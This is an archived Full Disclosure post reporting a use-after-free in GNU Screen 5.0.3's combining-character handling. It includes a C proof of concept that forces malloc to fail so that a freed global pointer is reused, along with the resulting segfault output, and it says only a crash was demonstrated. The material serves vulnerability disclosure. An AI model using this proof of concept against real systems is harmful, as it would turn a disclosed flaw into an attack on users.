---
title: GNU Screen 5.0.3: use-after-free in utf8_handle_comb()	(encoding.c:1024)
url: https://seclists.org/fulldisclosure/2026/Dec/14
source: Full Disclosure
date: 2026-12-08
fetch_date: 2026-12-09T13:51:20.921807
---

# GNU Screen 5.0.3: use-after-free in utf8_handle_comb()	(encoding.c:1024)

[![](/shared/images/nst-icons.svg#menu)](#menu)
![](/shared/images/nst-icons.svg#close)
[![Home page logo](/images/sitelogo.png)](/)

[Nmap.org](https://nmap.org/)
[Npcap.com](https://npcap.com/)
[Seclists.org](https://seclists.org/)
[Sectools.org](https://sectools.org)
[Insecure.org](https://insecure.org/)

![](/shared/images/nst-icons.svg#search)

[![fulldisclosure logo](/images/fulldisclosure-logo.png)](/fulldisclosure/)

## [Full Disclosure](/fulldisclosure/) mailing list archives

[![Previous](/images/left-icon-16x16.png)](13)
[By Date](date.html#14)
[![Next](/images/right-icon-16x16.png)](15)

[![Previous](/images/left-icon-16x16.png)](13)
[By Thread](index.html#14)
[![Next](/images/right-icon-16x16.png)](15)

![](/shared/images/nst-icons.svg#search)

# GNU Screen 5.0.3: use-after-free in utf8\_handle\_comb() (encoding.c:1024)

---

*From*: Agent Spooky's Fun Parade via Fulldisclosure <fulldisclosure () seclists org>
*Date*: Sun, 06 Dec 2026 21:54:12 +0000

---

```
Agent Spooky's Fun Parade hereby reports, with the composure of a concierge handing out keys to a wing that was
demolished at lunch, a use-after-free in GNU Screen 5.0.3's utf8_handle_comb() at encoding.c:1024.

If either of the two follow-up allocations in utf8_handle_comb() fails, the function frees the global combchars array
and leaves the pointer set. The hotel has torn down the annex but left the key hanging behind the desk. The next
combining character in the terminal stream arrives at comb_tofront(), takes the key and walks into freed memory.

On impact: the first combining character reaches this path with no authentication. The free happens only when malloc
returns NULL, and we forced that with Screen's own malloc mock.¹ We linked the PoC below against the 5.0.3 objects and
ran it three times. Every time, the second call segfaulted at encoding.c:997. That is a crash and nothing more. We did
not demonstrate code execution, and the parade won't book this bug into a suite it never checked into.

#define _GNU_SOURCE
#include "screen.h"
#include "encoding.h"
#include <stdio.h>
#include <stdlib.h>
extern void *combchars;
extern void *__libc_malloc(size_t);
static int fail_allocs;
void *malloc(size_t n)
{
   if (fail_allocs > 0) { fail_allocs--; return NULL; }
   return __libc_malloc(n);
}
int main(void)
{
   struct mchar a = { 0 }, b = { 0 };
   a.image = 'a'; b.image = 'b';
   fail_allocs = 1;
   utf8_handle_comb(0x0301, &a); /* calloc ok, malloc fails: freed, not NULLed */
   fail_allocs = 0;
   fprintf(stderr, "combchars: %p\n", (void *)combchars);
   utf8_handle_comb(0x0302, &b); /* UAF in comb_tofront() */
   return 0;
}

combchars: 0x55e2b8a0a010
Segmentation fault (core dumped)

The root cause is a dangling global pointer on the allocation-failure path: the array is freed and the pointer is not
cleared, as the PoC's comment puts it. This report includes no suggested patch, and we are not going to improvise one
in the margins of an email.²

CWE-416 Use After Free. Severity: MediumCVSS:4.0/AV:L/AC:H/AT:P/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N (5.7, CVSS-B).

What's proven is a freed array, a stale pointer, and a segfault on demand once malloc is made to say no. Everything
grander stays locked up with the demolished wing.

¹ Getting malloc to refuse is the hard part of the act, and Screen happens to keep a stagehand on payroll for exactly
that.
² The maintainers know the building better than the parade does.

Cheers!

Agent Spooky's Fun ParadeSecurity findings, narrated with a straight face and a CVSS calculator
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```

---

[![Previous](/images/left-icon-16x16.png)](13)
[By Date](date.html#14)
[![Next](/images/right-icon-16x16.png)](15)

[![Previous](/images/left-icon-16x16.png)](13)
[By Thread](index.html#14)
[![Next](/images/right-icon-16x16.png)](15)

### Current thread:

* **GNU Screen 5.0.3: use-after-free in utf8\_handle\_comb() (encoding.c:1024)** *Agent Spooky's Fun Parade via Fulldisclosure (Dec 07)*

![](/shared/images/nst-icons.svg#search)

## [Nmap Security Scanner](https://nmap.org/)

* [Ref Guide](https://nmap.org/book/man.html)* [Install Guide](https://nmap.org/book/install.html)* [Docs](https://nmap.org/docs.html)* [Download](https://nmap.org/download.html)* [Nmap OEM](https://nmap.org/oem/)

## [Npcap packet capture](https://npcap.com/)

* [User's Guide](https://npcap.com/guide/)* [API docs](https://npcap.com/guide/npcap-devguide.html#npcap-api)* [Download](https://npcap.com/#download)* [Npcap OEM](https://npcap.com/oem/)

## [Security Lists](https://seclists.org/)

* [Nmap Announce](https://seclists.org/nmap-announce/)* [Nmap Dev](https://seclists.org/nmap-dev/)* [Full Disclosure](https://seclists.org/fulldisclosure/)* [Open Source Security](https://seclists.org/oss-sec/)* [BreachExchange](https://seclists.org/dataloss/)

## [Security Tools](https://sectools.org)

* [Vuln scanners](https://sectools.org/tag/vuln-scanners/)* [Password audit](https://sectools.org/tag/pass-audit/)* [Web scanners](https://sectools.org/tag/web-scanners/)* [Wireless](https://sectools.org/tag/wireless/)* [Exploitation](https://sectools.org/tag/sploits/)

## [About](https://insecure.org/)

* [About/Contact](https://insecure.org/fyodor/)* [Privacy](https://insecure.org/privacy.html)* [Advertising](https://insecure.org/advertising.html)* [Nmap Public Source License](https://nmap.org/npsl/)

[![](/shared/images/nst-icons.svg#twitter)](https://twitter.com/nmap "Visit us on Twitter")
[![](/shared/images/nst-icons.svg#facebook)](https://facebook.com/nmap "Visit us on Facebook")
[![](/shared/images/nst-icons.svg#github)](https://github.com/nmap/ "Visit us on Github")
[![](/shared/images/nst-icons.svg#reddit)](https://reddit.com/r/nmap/ "Discuss Nmap on Reddit")